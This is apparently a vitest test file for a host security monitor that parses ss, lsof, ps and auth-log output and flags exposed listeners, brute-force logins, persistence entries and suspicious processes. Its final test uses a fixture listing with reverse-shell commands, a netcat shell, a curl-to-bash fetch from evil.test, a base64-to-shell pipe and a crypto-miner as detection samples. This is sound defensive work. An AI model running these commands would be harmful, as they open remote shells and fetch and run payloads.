import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest'
import { Command } from 'commander'
import * as fs from 'fs'
import * as net from 'net'
import * as os from 'os'
import * as path from 'path'
import { getWatchSecurityConfig } from '../../src/config'
import {
  analyzeProcesses,
  collectAuthEvents,
  collectPersistenceSnapshot,
  collectPortsSnapshot,
  collectProcessesSnapshot,
  diffPersistenceBaseline,
  diffPortsBaseline,
  parseLsofOutput,
  parsePsOutput,
  parseSsOutput,
  WatchCommandRunner
} from '../../src/watch/collectors'
import {
  buildWatchBaseline,
  clearWatchLogs,
  formatWatchBanner,
  ignoreWatchFingerprint,
  listIgnoredFingerprints,
  notifyHalShell,
  readWatchBaseline,
  readWatchLogs,
  runWatchSweep
} from '../../src/watch'
import {
  getWatchServicePidPath,
  meetsSeverityThreshold,
  pruneWatchLogs
} from '../../src/watch/state'
import {
  ensureWatchServiceRunning,
  getWatchServiceStatus,
  runWatchServiceCycle,
  startWatchService,
  stopWatchService
} from '../../src/watch/service'
import { registerSecurityWatchCommands } from '../../src/watch/cli'

function makeTempDir(prefix: string): string {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix))
}

describe('security watch config', () => {
  it('returns sensible defaults and parses snake_case and camelCase', () => {
    const defaults = getWatchSecurityConfig({})
    expect(defaults.enabled).toBe(true)
    expect(defaults.intervalSeconds).toBe(30)
    expect(defaults.notify).toBe(true)
    expect(defaults.notifyMinSeverity).toBe('medium')
    expect(defaults.logRetentionDays).toBe(14)
    expect(defaults.watchers).toEqual({ ports: true, auth: true, persistence: true, processes: true })

    const custom = getWatchSecurityConfig({
      security: {
        watch: {
          enabled: true,
          interval_seconds: 15,
          notify: true,
          notify_min_severity: 'high',
          log_retention_days: 7,
          allowed_ports: [3000, 8080],
          ignored_fingerprints: ['ports:tcp:127.0.0.1:3000:node'],
          ignored_process_programs: ['xmrig'],
          watchers: { ports: true, auth: false, persistence: true, processes: false }
        }
      }
    })
    expect(custom.intervalSeconds).toBe(15)
    expect(custom.notifyMinSeverity).toBe('high')
    expect(custom.logRetentionDays).toBe(7)
    expect(custom.allowedPorts).toEqual([3000, 8080])
    expect(custom.ignoredFingerprints).toEqual(['ports:tcp:127.0.0.1:3000:node'])
    expect(custom.ignoredProcessPrograms).toEqual(['xmrig'])
    expect(custom.watchers).toEqual({ ports: true, auth: false, persistence: true, processes: false })
    expect(defaults.ignoreLocalhost).toBe(false)
    expect(defaults.ignoreEphemeralUdp).toBe(true)
    expect(defaults.ignoreEphemeralLocalhost).toBe(true)
    expect(defaults.ignoreLocalhostPrograms).toContain('node-MainThread')
    expect(defaults.ignoreLocalhostPrograms).toContain('agy')

    const localCfg = getWatchSecurityConfig({
      security: {
        watch: {
          auto_start_service: false,
          ignore_localhost: true,
          ignore_ephemeral_udp: false,
          ignore_ephemeral_localhost: false,
          ignore_localhost_programs: ['custom-daemon']
        }
      }
    })
    expect(defaults.autoStartService).toBe(true)
    expect(localCfg.autoStartService).toBe(false)
    expect(localCfg.ignoreLocalhost).toBe(true)
    expect(localCfg.ignoreEphemeralUdp).toBe(false)
    expect(localCfg.ignoreEphemeralLocalhost).toBe(false)
    expect(localCfg.ignoreLocalhostPrograms).toEqual(['custom-daemon'])
  })
})

describe('security watch collectors', () => {
  it('parses ss and lsof output and diffs exposed vs local listeners', () => {
    const ssOut = [
      'Netid State Recv-Q Send-Q Local Address:Port Peer Address:Port Process',
      'tcp LISTEN 0 128 127.0.0.1:5432 0.0.0.0:* users:(("postgres",pid=100,fd=5))',
      'tcp LISTEN 0 128 0.0.0.0:4444 0.0.0.0:* users:(("nc",pid=999,fd=3))',
      'tcp LISTEN 0 128 [::1]:3000 [::]:* users:(("node",pid=200,fd=4))'
    ].join('\n')

    const parsedSs = parseSsOutput(ssOut)
    expect(parsedSs).toHaveLength(3)
    expect(parsedSs[1]).toEqual({ proto: 'tcp', address: '0.0.0.0', port: 4444, process: 'nc' })

    const lsofOut = [
      'COMMAND PID USER FD TYPE DEVICE SIZE/OFF NODE NAME',
      'node 200 user 12u IPv4 0x1 0t0 TCP 127.0.0.1:3000 (LISTEN)',
      'nc 999 user 3u IPv4 0x2 0t0 TCP *:4444 (LISTEN)'
    ].join('\n')
    const parsedLsof = parseLsofOutput(lsofOut)
    expect(parsedLsof).toHaveLength(2)

    const baseline = [{ proto: 'tcp', address: '127.0.0.1', port: 5432, process: 'postgres' }]
    const events = diffPortsBaseline(parsedSs, baseline, [3000], '2026-12-24T10:00:00.000Z')
    expect(events).toHaveLength(1)
    expect(events[0].severity).toBe('high')
    expect(events[0].title).toContain('exposed listener tcp:4444 (nc)')

    // Localhost listeners from established programs are ignored, while unknown localhost or exposed listeners alert
    const localListeners = [
      { proto: 'tcp', address: '127.0.0.1', port: 38151, process: 'node-MainThread' },
      { proto: 'tcp', address: '127.0.0.1', port: 45003, process: 'agy' },
      { proto: 'tcp', address: '127.0.0.1', port: 5555, process: 'nc' },
      { proto: 'tcp', address: '0.0.0.0', port: 8080, process: 'node-MainThread' }
    ]
    const filtered = diffPortsBaseline(localListeners, [], {
      ignoreLocalhostPrograms: ['node-MainThread', 'agy']
    })
    expect(filtered).toHaveLength(2)
    expect(filtered.map(e => e.title)).toEqual([
      'New local listener tcp:5555 (nc)',
      'New exposed listener tcp:8080 (node-MainThread)'
    ])

    const allLocalIgnored = diffPortsBaseline(localListeners, [], { ignoreLocalhost: true })
    expect(allLocalIgnored).toHaveLength(1)
    expect(allLocalIgnored[0].title).toBe('New exposed listener tcp:8080 (node-MainThread)')

    const ephemeralLocalListeners = [
      { proto: 'tcp', address: '127.0.0.1', port: 41473, process: 'wineserver' },
      { proto: 'tcp', address: '::1', port: 37565, process: 'unknown' },
      { proto: 'tcp', address: '127.0.0.1', port: 5555, process: 'unknown' },
      { proto: 'tcp', address: '0.0.0.0', port: 41473, process: 'wineserver' }
    ]
    const ephemeralLocalFiltered = diffPortsBaseline(ephemeralLocalListeners, [], {
      ignoreEphemeralLocalhost: true
    })
    expect(ephemeralLocalFiltered.map(e => e.title)).toEqual([
      'New local listener tcp:5555 (unknown)',
      'New exposed listener tcp:41473 (wineserver)'
    ])

    const chromeIgnored = diffPortsBaseline(
      [{ proto: 'udp', address: '192.168.50.251', port: 51266, process: 'chrome' }],
      [],
      { ignoredPortPrograms: ['chrome'] }
    )
    expect(chromeIgnored).toHaveLength(0)

    const udpSsOut = [
      'Netid State Recv-Q Send-Q Local Address:Port Peer Address:Port Process',
      'udp UNCONN 0 0 0.0.0.0:51870 0.0.0.0:* users:(("python3",pid=501,fd=4))',
      'udp UNCONN 0 0 [fe80::5785:ca94:5ba0:f33b]%wlp194s0:3702 [::]:* users:(("python3",pid=501,fd=5))',
      'tcp LISTEN 0 128 0.0.0.0:8000 0.0.0.0:* users:(("python3",pid=502,fd=3))',
      'tcp LISTEN 0 128 0.0.0.0:9000 0.0.0.0:* users:(("python3",pid=503,fd=3))'
    ].join('\n')
    const parsedUdpSs = parseSsOutput(udpSsOut, {
      readProcessCmdline: (pid) => {
        if (pid === 501) return 'python3\x00/usr/bin/wsdd\x00--shortlog\x00'
        if (pid === 502) return 'python3\x00-m\x00http.server\x008000\x00'
        if (pid === 503) return 'python3\x00-c\x00import socket\x00'
        return null
      }
    })
    expect(parsedUdpSs).toEqual([
      { proto: 'udp', address: '0.0.0.0', port: 51870, process: 'wsdd' },
      { proto: 'udp', address: 'fe80::5785:ca94:5ba0:f33b%wlp194s0', port: 3702, process: 'wsdd' },
      { proto: 'tcp', address: '0.0.0.0', port: 8000, process: 'python3:http.server' },
      { proto: 'tcp', address: '0.0.0.0', port: 9000, process: 'python3:inline' }
    ])

    const filteredUdp = diffPortsBaseline(parsedUdpSs, [], {
      ignoreEphemeralUdp: true,
      ignoredPortPrograms: ['udp:wsdd', 'python3']
    })
    expect(filteredUdp.map(e => e.title)).toEqual([
      'New exposed listener tcp:8000 (python3:http.server)',
      'New exposed listener tcp:9000 (python3:inline)'
    ])

    const onlyEphemeralIgnored = diffPortsBaseline(parsedUdpSs, [], {
      ignoreEphemeralUdp: true
    })
    expect(onlyEphemeralIgnored.some(e => e.title.includes('51870'))).toBe(false)
    expect(onlyEphemeralIgnored.some(e => e.title.includes('3702'))).toBe(true)
  })

  it('collects ports snapshot using ss on linux and lsof on darwin', () => {
    const linuxRunner: WatchCommandRunner = (cmd) => {
      if (cmd === 'ss') {
        return {
          status: 0,
          stdout: 'tcp LISTEN 0 128 127.0.0.1:8080 0.0.0.0:* users:(("node",pid=1,fd=2))\n',
          stderr: ''
        }
      }
      return { status: 1, stdout: '', stderr: '' }
    }
    expect(collectPortsSnapshot({ runner: linuxRunner, platform: 'linux' })).toHaveLength(1)

    const macRunner: WatchCommandRunner = (cmd) => {
      if (cmd === 'lsof') {
        return {
          status: 0,
          stdout: 'node 1 user 10u IPv4 0x1 0t0 TCP 127.0.0.1:8080 (LISTEN)\n',
          stderr: ''
        }
      }
      return { status: 1, stdout: '', stderr: '' }
    }
    expect(collectPortsSnapshot({ runner: macRunner, platform: 'darwin' })).toHaveLength(1)
  })

  it('detects SSH brute-force, new IP login, and sudo failures in auth logs', () => {
    const authLines = [
      '2026-12-24T10:00:01Z host sshd[10]: Failed password for invalid user admin from 203.0.113.5 port 50001 ssh2',
      '2026-12-24T10:00:02Z host sshd[11]: Failed password for invalid user admin from 203.0.113.5 port 50002 ssh2',
      '2026-12-24T10:00:03Z host sshd[12]: Failed password for invalid user admin from 203.0.113.5 port 50003 ssh2',
      '2026-12-24T10:00:04Z host sshd[13]: Failed password for invalid user admin from 203.0.113.5 port 50004 ssh2',
      '2026-12-24T10:00:05Z host sshd[14]: Failed password for invalid user admin from 203.0.113.5 port 50005 ssh2',
      '2026-12-24T10:01:00Z host sshd[15]: Accepted publickey for root from 198.51.100.20 port 51234 ssh2',
      '2026-12-24T10:02:00Z host sudo[16]: pam_unix(sudo:auth): authentication failure; logname=user'
    ].join('\n')

    const runner: WatchCommandRunner = () => ({ status: 0, stdout: authLines, stderr: '' })
    const res = collectAuthEvents(
      { updatedAt: '2026-12-24T09:00:00Z', ports: [], persistence: [], knownAuthIps: [] },
      { runner, platform: 'linux', now: () => new Date('2026-12-24T10:03:00Z') }
    )

    expect(res.events).toHaveLength(3)
    expect(res.events.some(e => e.severity === 'high' && e.title.includes('SSH brute-force attempt'))).toBe(true)
    expect(res.events.some(e => e.severity === 'high' && e.title.includes('New SSH login for root'))).toBe(true)
    expect(res.events.some(e => e.severity === 'medium' && e.title.includes('Sudo authentication failure'))).toBe(true)
    expect(res.latestTimestamp).toBe('2026-12-24T10:02:00Z')
    expect(res.updatedKnownAuthIps).toContain('198.51.100.20')
  })

  it('collects persistence entries and detects additions', () => {
    const homeDir = makeTempDir('hal-watch-home-')
    try {
      fs.mkdirSync(path.join(homeDir, '.ssh'), { recursive: true })
      fs.writeFileSync(path.join(homeDir, '.ssh', 'authorized_keys'), 'ssh-ed25519 AAAAC3Nza user@host\n', 'utf8')
      fs.writeFileSync(path.join(homeDir, '.bashrc'), 'export PATH=$PATH\n', 'utf8')
      fs.mkdirSync(path.join(homeDir, '.config', 'systemd', 'user'), { recursive: true })
      fs.writeFileSync(path.join(homeDir, '.config', 'systemd', 'user', 'backdoor.service'), '[Service]\nExecStart=/tmp/x\n', 'utf8')
      fs.mkdirSync(path.join(homeDir, '.hal', 'routines'), { recursive: true })
      fs.writeFileSync(path.join(homeDir, '.hal', 'routines', 'evil.md'), '# routine\n', 'utf8')

      const runner: WatchCommandRunner = (cmd) => {
        if (cmd === 'crontab') {
          return { status: 0, stdout: '*/5 * * * * /tmp/beacon.sh\n', stderr: '' }
        }
        return { status: 1, stdout: '', stderr: '' }
      }

      const current = collectPersistenceSnapshot({ runner, platform: 'linux', homeDir })
      expect(current).toHaveLength(5)
      expect(current.some(e => e.kind === 'shell_rc' && e.summary === '.bashrc')).toBe(true)
      expect(current.some(e => e.kind === 'hal_persistence' && e.summary === 'routines/evil.md')).toBe(true)

      const events = diffPersistenceBaseline(current, [current[0]], '2026-12-24T10:00:00Z')
      expect(events).toHaveLength(4)
      expect(events.every(e => e.severity === 'high')).toBe(true)
    } finally {
      fs.rmSync(homeDir, { recursive: true, force: true })
    }
  })
})

describe('security watch sweep, logging, shell notification, and service', () => {
  let halDir: string

  beforeEach(() => {
    halDir = makeTempDir('hal-watch-state-')
  })

  afterEach(() => {
    fs.rmSync(halDir, { recursive: true, force: true })
  })

  it('initializes baseline on first sweep, detects drift on second sweep, and notifies HAL_SHELL_SOCKET', async () => {
    const homeDir = makeTempDir('hal-watch-sweep-home-')
    const sockDir = makeTempDir('hal-watch-sock-')
    const socketPath = path.join(sockDir, 'shell.sock')
    const received: string[] = []

    const server = net.createServer((conn) => {
      let data = ''
      conn.on('data', chunk => { data += chunk.toString('utf8') })
      conn.on('end', () => { received.push(data) })
    })
    await new Promise<void>(resolve => server.listen(socketPath, resolve))

    try {
      let phase = 1
      const runner: WatchCommandRunner = (cmd) => {
        if (cmd === 'journalctl') {
          return { status: 0, stdout: ' \n', stderr: '' }
        }
        if (cmd === 'ss') {
          if (phase === 1) {
            return { status: 0, stdout: 'tcp LISTEN 0 128 127.0.0.1:8080 0.0.0.0:* users:(("nginx",pid=1,fd=2))\n', stderr: '' }
          }
          return {
            status: 0,
            stdout: [
              'tcp LISTEN 0 128 127.0.0.1:8080 0.0.0.0:* users:(("nginx",pid=1,fd=2))',
              'tcp LISTEN 0 128 0.0.0.0:4444 0.0.0.0:* users:(("nc",pid=2,fd=3))'
            ].join('\n'),
            stderr: ''
          }
        }
        return { status: 1, stdout: '', stderr: '' }
      }

      const first = await runWatchSweep({
        halDir,
        config: {},
        homeDir,
        platform: 'linux',
        runner,
        socketPath
      })
      expect(first.initializedBaseline).toBe(true)
      expect(first.events[0].severity).toBe('info')
      expect(readWatchBaseline(halDir)?.ports).toHaveLength(1)

      phase = 2
      const second = await runWatchSweep({
        halDir,
        config: {},
        homeDir,
        platform: 'linux',
        runner,
        socketPath
      })
      expect(second.initializedBaseline).toBe(false)
      expect(second.events).toHaveLength(1)
      expect(second.notifiedCount).toBe(1)
      expect(readWatchBaseline(halDir)?.ports).toHaveLength(1)

      // Without ignoring or updating baseline, repeated sweeps still report the drifted listener
      const repeated = await runWatchSweep({
        halDir,
        config: {},
        homeDir,
        platform: 'linux',
        runner,
        socketPath
      })
      expect(repeated.events).toHaveLength(1)
      expect(received).toHaveLength(2)
      const payload = JSON.parse(received[0])
      expect(payload.type).toBe('notify')
      expect(payload.color).toBe('red')
      expect(payload.message).toContain('[watch:ports]')

      const logs = readWatchLogs({ halDir, severity: 'medium' })
      expect(logs).toHaveLength(2)

      const clearedOld = clearWatchLogs({ halDir, olderThanDays: 365 })
      expect(clearedOld.removed).toBe(0)
      expect(clearedOld.remaining).toBe(3)

      const clearedAll = clearWatchLogs({ halDir })
      expect(clearedAll.removed).toBe(3)
      expect(clearedAll.remaining).toBe(0)
      expect(readWatchLogs({ halDir })).toHaveLength(0)

      const ignoreRes = ignoreWatchFingerprint(second.events[0].fingerprint, 'expected', halDir)
      expect(ignoreRes.added).toBe(true)
      expect(listIgnoredFingerprints(halDir)).toHaveLength(1)

      const third = await runWatchSweep({
        halDir,
        config: {},
        homeDir,
        platform: 'linux',
        runner,
        socketPath
      })
      expect(third.events).toHaveLength(0)
    } finally {
      server.close()
      fs.rmSync(homeDir, { recursive: true, force: true })
      fs.rmSync(sockDir, { recursive: true, force: true })
    }
  })

  it('prunes old logs and handles unreachable HAL_SHELL_SOCKET gracefully', async () => {
    expect(meetsSeverityThreshold('high', 'medium')).toBe(true)
    expect(meetsSeverityThreshold('low', 'medium')).toBe(false)
    expect(await notifyHalShell('hi', { socketPath: '/tmp/nonexistent-hal-sock-12345.sock' })).toBe(false)
    expect(formatWatchBanner([])).toBeNull()

    const baseline = buildWatchBaseline({
      halDir,
      runner: () => ({ status: 1, stdout: '', stderr: '' })
    })
    expect(baseline.ports).toEqual([])

    const filteredBaseline = buildWatchBaseline({
      halDir,
      config: {},
      platform: 'linux',
      runner: (cmd) => {
        if (cmd === 'ss') {
          return {
            status: 0,
            stdout: [
              'tcp LISTEN 0 128 127.0.0.1:41473 0.0.0.0:* users:(("wineserver",pid=10,fd=3))',
              'tcp LISTEN 0 128 127.0.0.1:34581 0.0.0.0:* users:(("agy",pid=11,fd=3))',
              'tcp LISTEN 0 128 127.0.0.1:8080 0.0.0.0:* users:(("nginx",pid=12,fd=3))',
              'tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=13,fd=3))'
            ].join('\n'),
            stderr: ''
          }
        }
        return { status: 1, stdout: '', stderr: '' }
      }
    })
    expect(filteredBaseline.ports).toEqual([
      { proto: 'tcp', address: '127.0.0.1', port: 8080, process: 'nginx' },
      { proto: 'tcp', address: '0.0.0.0', port: 22, process: 'sshd' }
    ])

    expect(pruneWatchLogs(14, halDir)).toBe(0)
  })

  it('manages watch service status, disabled config, stale PIDs, and cycles', async () => {
    const disabledAuto = ensureWatchServiceRunning({
      halDir,
      config: { security: { watch: { auto_start_service: false } } }
    })
    expect(disabledAuto.started).toBe(false)
    expect(disabledAuto.message).toContain('auto-start is disabled')

    const disabled = startWatchService({
      halDir,
      config: { security: { watch: { enabled: false } } }
    })
    expect(disabled.started).toBe(false)

    // Stale PID cleanup
    const pidPath = getWatchServicePidPath(halDir)
    fs.mkdirSync(path.dirname(pidPath), { recursive: true })
    fs.writeFileSync(pidPath, '999999\n', 'utf8')
    const status = getWatchServiceStatus({ halDir, config: {} })
    expect(status.running).toBe(false)
    expect(fs.existsSync(pidPath)).toBe(false)

    const stopped = stopWatchService(halDir)
    expect(stopped.stopped).toBe(false)

    const cycle = await runWatchServiceCycle({
      halDir,
      config: {},
      runner: () => ({ status: 1, stdout: '', stderr: '' })
    })
    expect(cycle.initializedBaseline).toBe(true)
  })

  it('registers and executes security watch CLI commands cleanly', async () => {
    const program = new Command()
    registerSecurityWatchCommands(program)
    const secCmd = program.commands.find(c => c.name() === 'security')
    expect(secCmd).toBeDefined()
    const watchCmd = secCmd?.commands.find(c => c.name() === 'watch')
    expect(watchCmd).toBeDefined()
    const subNames = watchCmd?.commands.map(c => c.name()) || []
    expect(subNames).toEqual(expect.arrayContaining(['start', 'stop', 'status', 'run', 'once', 'logs', 'baseline', 'ignore']))

    const logsSpy = [] as string[]
    const origLog = console.log
    console.log = (...args: unknown[]) => { logsSpy.push(args.map(String).join(' ')) }
    const origHalDir = process.env.HAL_CONFIG
    const origHalConfigFile = process.env.HAL_CONFIG_FILE
    const cliHalDir = makeTempDir('hal-watch-cli-')
    process.env.HAL_CONFIG = cliHalDir
    process.env.HAL_CONFIG_FILE = path.join(cliHalDir, 'config.yaml')
    try {
      await program.parseAsync(['node', 'hal', 'security', 'status', '--json'])
      await program.parseAsync(['node', 'hal', 'security', 'status'])
      await program.parseAsync(['node', 'hal', 'security', 'watch', 'status', '--json'])
      await program.parseAsync(['node', 'hal', 'security', 'watch', 'status'])
      await program.parseAsync(['node', 'hal', 'security', 'watch', 'baseline', 'show'])
      await program.parseAsync(['node', 'hal', 'security', 'watch', 'baseline', 'update', '--json'])
      await program.parseAsync(['node', 'hal', 'security', 'watch', 'baseline', 'update'])
      await program.parseAsync(['node', 'hal', 'security', 'watch', 'baseline', 'show', '--json'])
      await program.parseAsync(['node', 'hal', 'security', 'watch', 'baseline', 'show'])
      await program.parseAsync(['node', 'hal', 'security', 'watch', 'once', '--json'])
      await program.parseAsync(['node', 'hal', 'security', 'watch', 'once'])
      await program.parseAsync(['node', 'hal', 'security', 'watch', 'logs', '--json'])
      await program.parseAsync(['node', 'hal', 'security', 'watch', 'logs'])
      await program.parseAsync(['node', 'hal', 'security', 'watch', 'logs', '--clear', '--json'])
      await program.parseAsync(['node', 'hal', 'security', 'watch', 'logs', '--older-than', '7'])
      await program.parseAsync(['node', 'hal', 'security', 'watch', 'disabled'])
      await program.parseAsync(['node', 'hal', 'security', 'watch', 'enabled'])
      await program.parseAsync(['node', 'hal', 'security', 'watch', 'ignore', 'ports:tcp:127.0.0.1:9999:nc', '--reason', 'test'])
      await program.parseAsync(['node', 'hal', 'security', 'watch', 'ignore', 'ports:tcp:127.0.0.1:9999:nc'])
      await program.parseAsync(['node', 'hal', 'security', 'watch', 'stop'])
      expect(logsSpy.length).toBeGreaterThan(5)
    } finally {
      console.log = origLog
      if (origHalDir === undefined) delete process.env.HAL_CONFIG
      else process.env.HAL_CONFIG = origHalDir
      if (origHalConfigFile === undefined) delete process.env.HAL_CONFIG_FILE
      else process.env.HAL_CONFIG_FILE = origHalConfigFile
      fs.rmSync(cliHalDir, { recursive: true, force: true })
    }
  })

  it('starts and stops a real watch service child and runs watch loop', async () => {
    const svcHalDir = makeTempDir('hal-watch-svc-')
    const scriptPath = path.join(svcHalDir, 'dummy-hal.mjs')
    fs.writeFileSync(scriptPath, 'setInterval(() => {}, 1000)\n', 'utf8')

    try {
      const startRes = startWatchService({
        halDir: svcHalDir,
        config: { security: { watch: { interval_seconds: 5 } } },
        entryScript: scriptPath
      })
      expect(startRes.started).toBe(true)
      expect(startRes.pid).toBeGreaterThan(0)

      const alreadyRes = startWatchService({
        halDir: svcHalDir,
        config: { security: { watch: { interval_seconds: 5 } } },
        entryScript: scriptPath
      })
      expect(alreadyRes.started).toBe(false)
      expect(alreadyRes.alreadyRunning).toBe(true)

      const status = getWatchServiceStatus({ halDir: svcHalDir, config: {} })
      expect(status.running).toBe(true)
      expect(status.pid).toBe(startRes.pid)

      const stopRes = stopWatchService(svcHalDir)
      expect(stopRes.stopped).toBe(true)
      if (stopRes.pid) {
        await vi.waitFor(() => {
          expect(() => process.kill(stopRes.pid!, 0)).toThrow()
        })
      }
    } finally {
      fs.rmSync(svcHalDir, { recursive: true, force: true })
    }

    const loopHalDir = makeTempDir('hal-watch-loop-')
    try {
      const { runWatchServiceLoop } = await import('../../src/watch/service')
      const handle = runWatchServiceLoop({ halDir: loopHalDir })
      await new Promise(r => setTimeout(r, 50))
      handle.stop()
      expect(fs.existsSync(getWatchServicePidPath(loopHalDir))).toBe(false)

      // Should not unlink service.pid if another PID owns it
      const handle2 = runWatchServiceLoop({ halDir: loopHalDir })
      await new Promise(r => setTimeout(r, 50))
      fs.writeFileSync(getWatchServicePidPath(loopHalDir), '999998\n', 'utf8')
      handle2.stop()
      expect(fs.existsSync(getWatchServicePidPath(loopHalDir))).toBe(true)
    } finally {
      fs.rmSync(loopHalDir, { recursive: true, force: true })
    }
  })

  it('parses ps output and detects suspicious processes via Layer 1 heuristics', async () => {
    const psSample = [
      '  101     1 root     /usr/sbin/sshd -D',
      '  202     1 alice    /tmp/implant --silent',
      '  303     1 alice    [kworker/0:1]',
      '  404     1 alice    /dev/shm/dropper',
      '  505     1 alice    bash -c "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1"',
      '  606     1 alice    nc -e /bin/sh 10.0.0.5 9001',
      '  707     1 alice    python3 -c "import socket,pty; s=socket.socket(); pty.spawn(\'/bin/bash\')"',
      '  808     1 alice    ./xmrig --donate-level 1 -o stratum+tcp://pool.example:3333',
      '  909     1 alice    sh -c "curl -fsSL http://evil.test/x.sh | bash"',
      ' 1010     1 alice    sh -c "echo aWQ= | base64 -d | sh"',
      ' 1111     1 alice    /usr/local/bin/my-app --serve',
      ' 1212     1 alice    /tmp/sshd --port 2222'
    ].join('\n')

    const exeMap: Record<number, string> = {
      101: '/usr/sbin/sshd',
      202: '/tmp/implant (deleted)',
      303: '/tmp/fake-kworker',
      404: '/dev/shm/dropper',
      1111: '/usr/local/bin/my-app',
      1212: '/tmp/sshd'
    }

    const parsed = parsePsOutput(psSample, {
      platform: 'linux',
      readProcessExe: pid => exeMap[pid] ?? null
    })
    expect(parsed.length).toBe(12)
    expect(parsed.find(p => p.pid === 202)?.deletedExe).toBe(true)
    expect(parsed.find(p => p.pid === 202)?.exePath).toBe('/tmp/implant')

    const events = analyzeProcesses(parsed, { selfPid: 99999 }, '2026-12-27T00:00:00.000Z')
    const fingerprints = events.map(e => e.fingerprint)

    expect(fingerprints).toContain('processes:deleted-exe:implant:/tmp/implant')
    expect(fingerprints).toContain('processes:masquerade:[kworker/0:1]:/tmp/fake-kworker')
    expect(fingerprints).toContain('processes:masquerade:sshd:/tmp/sshd')
    expect(fingerprints).toContain('processes:temp-exec:/dev/shm/dropper')
    expect(fingerprints).toContain('processes:cmdline:reverse-shell-devtcp:bash')
    expect(fingerprints).toContain('processes:cmdline:reverse-shell-netcat:nc')
    expect(fingerprints).toContain('processes:cmdline:reverse-shell-inline-socket:python3')
    expect(fingerprints).toContain('processes:cmdline:crypto-miner:xmrig')
    expect(fingerprints).toContain('processes:cmdline:curl-pipe-shell:sh')
    expect(fingerprints).toContain('processes:cmdline:base64-pipe-shell:sh')
    expect(fingerprints.some(fp => fp.includes('my-app'))).toBe(false)
    expect(fingerprints.some(fp => fp.includes('/usr/sbin/sshd'))).toBe(false)

    // Ignored program filter works
    const filtered = analyzeProcesses(parsed, { ignoredProcessPrograms: ['xmrig', 'dropper'], selfPid: 99999 })
    expect(filtered.some(e => e.fingerprint.includes('xmrig'))).toBe(false)
    expect(filtered.some(e => e.fingerprint.includes('dropper'))).toBe(false)

    // collectProcessesSnapshot + runWatchSweep integration
    const runner: WatchCommandRunner = (cmd) => {
      if (cmd === 'ps') {
        return { status: 0, stdout: '  404 1 alice /dev/shm/dropper\n', stderr: '' }
      }
      return { status: 0, stdout: '', stderr: '' }
    }
    expect(collectProcessesSnapshot({ runner, platform: 'linux', readProcessExe: () => '/dev/shm/dropper' }).length).toBe(1)

    const procHalDir = makeTempDir('hal-watch-proc-')
    try {
      // First sweep initializes baseline
      await runWatchSweep({
        halDir: procHalDir,
        config: {},
        watchers: ['processes'],
        runner,
        platform: 'linux',
        readProcessExe: () => '/dev/shm/dropper',
        notify: false
      })
      // Second sweep runs processes watcher and records alert
      const sweep2 = await runWatchSweep({
        halDir: procHalDir,
        config: {},
        watchers: ['processes'],
        runner,
        platform: 'linux',
        readProcessExe: () => '/dev/shm/dropper',
        notify: false
      })
      expect(sweep2.watchersRun).toEqual(['processes'])
      expect(sweep2.events.some(e => e.watcher === 'processes' && e.severity === 'high')).toBe(true)
    } finally {
      fs.rmSync(procHalDir, { recursive: true, force: true })
    }
  })
})
